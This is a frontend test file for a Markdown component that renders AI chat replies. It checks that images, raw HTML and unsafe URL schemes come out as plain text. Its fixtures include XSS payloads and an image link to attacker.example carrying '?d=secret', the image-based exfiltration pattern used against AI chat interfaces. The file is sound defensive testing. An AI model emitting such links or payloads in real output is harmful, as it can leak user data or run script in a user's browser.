/**
 * @vitest-environment jsdom
 */
import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, beforeAll, describe, expect, test } from "vitest";

import { Markdown, preloadMarkdown } from "./markdown";
import { markdownVisuallyHiddenStyle } from "./markdown/markdown-style";
import { markdownUrlTransform } from "./markdown/streamdown-markdown";

// Replies draw at once once the Markdown renderer has loaded.
beforeAll(() => preloadMarkdown(undefined));
afterEach(cleanup);

describe("Markdown", () => {
  test("renders no image, not even its alt text", () => {
    const { container } = render(
      <Markdown>
        {"Before ![leak](https://attacker.example/a.png?d=secret) after"}
      </Markdown>,
    );

    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toBe("Before  after");
  });

  test("keeps https, http and mailto link URLs", () => {
    render(
      <Markdown>
        {
          "[docs](https://hash.ai/docs) [plain](http://example.com/a) [mail](mailto:help@hash.ai)"
        }
      </Markdown>,
    );

    expect(
      screen.getByRole("link", { name: "docs" }).getAttribute("href"),
    ).toBe("https://hash.ai/docs");
    expect(
      screen.getByRole("link", { name: "plain" }).getAttribute("href"),
    ).toBe("http://example.com/a");
    expect(
      screen.getByRole("link", { name: "mail" }).getAttribute("href"),
    ).toBe("mailto:help@hash.ai");
  });

  test("opens a web link in a new tab, and leaves a mailto link to the mail client", () => {
    render(
      <Markdown>
        {
          "[docs](https://hash.ai/docs) [plain](HTTP://example.com/a) www.hash.ai [mail](mailto:help@hash.ai)"
        }
      </Markdown>,
    );

    for (const name of ["docs", "plain", "www.hash.ai"]) {
      const link = screen.getByRole("link", { name });
      expect(link.getAttribute("target")).toBe("_blank");
      expect(link.getAttribute("rel")).toBe("noopener noreferrer");
    }
    const mail = screen.getByRole("link", { name: "mail" });
    expect(mail.hasAttribute("target")).toBe(false);
    expect(mail.hasAttribute("rel")).toBe(false);
  });

  test("draws a link with a dropped URL as its text, with no link element", () => {
    const { container } = render(
      <Markdown>{"[click](javascript:alert(1))"}</Markdown>,
    );

    expect(container.textContent).toBe("click");
    expect(container.querySelector("a")).toBeNull();
    expect(container.querySelector("[href]")).toBeNull();
    expect(container.querySelector("[title]")).toBeNull();
    expect(container.textContent).not.toContain("[blocked]");
  });

  test("links bare web addresses and emails, and leaves other schemes as text", () => {
    const { container } = render(
      <Markdown>
        {
          "See www.hash.ai or help@hash.ai, not javascript:alert(1) or data:text/html,hi"
        }
      </Markdown>,
    );

    expect(
      [...container.querySelectorAll("a")].map((link) =>
        link.getAttribute("href"),
      ),
    ).toEqual(["http://www.hash.ai", "mailto:help@hash.ai"]);
    expect(container.textContent).toContain("javascript:alert(1)");
    expect(container.textContent).toContain("data:text/html,hi");
  });

  test.each([
    "javascript:alert(1)",
    "JAVASCRIPT:alert(1)",
    "data:text/html,hi",
    "vbscript:msgbox",
    "//attacker.example/a",
    "/relative/path",
    "#heading",
    "",
  ])("drops the URL %j", (url) => {
    expect(markdownUrlTransform(url)).toBe("");
  });

  test("keeps ordinary markdown structure", () => {
    const { container } = render(
      <Markdown>
        {"# Title\n\n**Bold** and `code`\n\n- one\n- two\n\n```\nblock\n```"}
      </Markdown>,
    );

    expect(container.querySelector("h1")?.textContent).toBe("Title");
    expect(container.querySelector("strong")?.textContent).toBe("Bold");
    expect(container.querySelector("p > code")?.textContent).toBe("code");
    expect(
      [...container.querySelectorAll("li")].map((item) => item.textContent),
    ).toEqual(["one", "two"]);
    expect(container.querySelector("pre > code")?.textContent).toBe("block\n");
  });

  test("renders emphasis, quotes and rules as their own elements", () => {
    const { container } = render(
      <Markdown>
        {"*soft* and **hard**\n\n> quoted\n\n---\n\n1. first"}
      </Markdown>,
    );

    expect(container.querySelector("em")?.textContent).toBe("soft");
    expect(container.querySelector("strong")?.textContent).toBe("hard");
    expect(container.querySelector("blockquote")?.textContent).toContain(
      "quoted",
    );
    expect(container.querySelector("hr")).not.toBeNull();
    expect(container.querySelector("ol > li")?.textContent).toBe("first");
  });

  test("renders a task list as disabled checkboxes", () => {
    const { container } = render(
      <Markdown>{"- [ ] todo\n- [x] done"}</Markdown>,
    );

    expect(container.querySelector("ul.contains-task-list")).not.toBeNull();
    expect(
      [...container.querySelectorAll("li.task-list-item input")].map(
        (input) => (input as HTMLInputElement).checked,
      ),
    ).toEqual([false, true]);
  });

  test("draws no element with a Tailwind class or a Streamdown control", () => {
    const { container } = render(
      <Markdown>
        {
          "# T\n\n**b** [l](https://hash.ai) `c`\n\n| a | b |\n| - | - |\n| 1 | 2 |\n\n```\nx\n```"
        }
      </Markdown>,
    );

    const root = container.firstElementChild;
    for (const element of root?.querySelectorAll("*") ?? []) {
      expect(element.getAttribute("data-streamdown")).toBeNull();
      expect(element.hasAttribute("node")).toBe(false);
    }
    expect(container.querySelector("button")).toBeNull();
  });

  describe("unfinished Markdown", () => {
    test.each([
      ["an unclosed bold", "**bold"],
      ["a half-written link", "see [half link"],
      ["a half-written image", "see ![a](https://evil.example/a.pn"],
    ])(
      "renders %s in a settled reply as its literal text",
      (_label, markdown) => {
        const { container } = render(<Markdown>{markdown}</Markdown>);

        expect(container.querySelector("strong, img")).toBeNull();
        expect(container.querySelector("a[href='']")).toBeNull();
        expect(container.textContent).toBe(markdown);
      },
    );

    test("completes an unclosed bold only while streaming", () => {
      const { container } = render(<Markdown isStreaming>{"**bold"}</Markdown>);

      expect(container.querySelector("strong")?.textContent).toBe("bold");
      expect(container.textContent).toBe("bold");
    });
  });

  test("renders footnotes with a visually hidden label and plain-text links", () => {
    const { container } = render(
      <Markdown>{"Claim[^1] here.\n\n[^1]: Source text."}</Markdown>,
    );

    const section = container.querySelector("section[data-footnotes]");
    expect(section?.textContent).toContain("Source text.");
    const label = container.querySelector("#footnote-label");
    expect(label?.textContent).toBe("Footnotes");
    expect(label?.getAttribute("class")).toBe(markdownVisuallyHiddenStyle);
    expect(container.querySelector(".sr-only")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
    expect(container.querySelector("sup")?.textContent).toBe("1");
  });

  test("leaves a model-written Footnotes heading visible", () => {
    const { container } = render(
      <Markdown>{"## Footnotes\n\nSome notes."}</Markdown>,
    );

    const heading = container.querySelector("h2");
    expect(heading?.textContent).toBe("Footnotes");
    expect(heading?.hasAttribute("class")).toBe(false);
  });

  describe("raw HTML in model text", () => {
    test.each([
      ["an image", '<img src="https://attacker.example/a.png" alt="x">'],
      ["an image with onerror", '<img src=x onerror="alert(1)">'],
      ["a javascript link", '<a href="javascript:alert(1)">go</a>'],
      ["an iframe", '<iframe src="https://attacker.example"></iframe>'],
      ["a script", "<script>alert(1)</script>"],
      ["a style", "<style>body { display: none }</style>"],
      ["a form", '<form action="https://attacker.example"><input></form>'],
      ["an onclick attribute", '<p onclick="alert(1)">hi</p>'],
      ["inline HTML in a paragraph", 'Hello <b onclick="alert(1)">there</b>'],
    ])("renders %s as literal text, not elements", (_label, html) => {
      const { container } = render(
        <Markdown>{`Before\n\n${html}\n\nAfter`}</Markdown>,
      );

      expect(
        container.querySelector("img, iframe, script, style, form, input, b"),
      ).toBeNull();
      expect(container.querySelector("[href^='javascript']")).toBeNull();
      for (const element of container.querySelectorAll("*")) {
        for (const attribute of element.getAttributeNames()) {
          expect(attribute.startsWith("on")).toBe(false);
        }
      }
      expect(container.textContent).toContain(html);
    });

    test("renders raw HTML as text while streaming too", () => {
      const { container } = render(
        <Markdown isStreaming>
          {'Hi <img src=x onerror="alert(1)"> <iframe src="https://a'}
        </Markdown>,
      );

      expect(container.querySelector("img, iframe")).toBeNull();
    });
  });

  describe("tables", () => {
    test("renders a settled table with its rows and cells", () => {
      const { container } = render(
        <Markdown>
          {
            "| Step | Owner |\n| --- | --- |\n| Intake | Clerk |\n| Review | Lead |\n\nAfter the table."
          }
        </Markdown>,
      );

      const table = container.querySelector("table");
      expect(
        [...(table?.querySelectorAll("th") ?? [])].map(
          (cell) => cell.textContent,
        ),
      ).toEqual(["Step", "Owner"]);
      expect(
        [...(table?.querySelectorAll("tbody tr") ?? [])].map((row) =>
          [...row.querySelectorAll("td")].map((cell) => cell.textContent),
        ),
      ).toEqual([
        ["Intake", "Clerk"],
        ["Review", "Lead"],
      ]);
      expect(container.textContent).not.toContain("|");
      expect(container.querySelector("table + p, div + p")?.textContent).toBe(
        "After the table.",
      );
    });

    // GFM itself reads a one-cell row as a row, so this holds without the
    // streaming repair too.
    test.each([false, true])(
      "draws a half-written row as a row (streaming: %s)",
      (isStreaming) => {
        const { container } = render(
          <Markdown isStreaming={isStreaming}>
            {"| Step | Owner |\n| --- | --- |\n| Intake | Clerk |\n| Rev"}
          </Markdown>,
        );

        const rows = container.querySelectorAll("tbody tr");
        expect(rows).toHaveLength(2);
        expect(rows[1]?.querySelector("td")?.textContent).toBe("Rev");
        expect(container.textContent).not.toContain("|");
      },
    );
  });

  describe("code blocks", () => {
    // CommonMark runs an unclosed fence to the end of the text, so this
    // holds without the streaming repair too.
    test.each([false, true])(
      "draws an unclosed fence as a code block (streaming: %s)",
      (isStreaming) => {
        const { container } = render(
          <Markdown isStreaming={isStreaming}>
            {"Here:\n\n```ts\nconst a = 1;\nconst b = 2;"}
          </Markdown>,
        );

        const code = container.querySelector("pre > code");
        expect(code?.textContent).toBe("const a = 1;\nconst b = 2;\n");
        expect(container.textContent).not.toContain("`");
      },
    );
  });
});
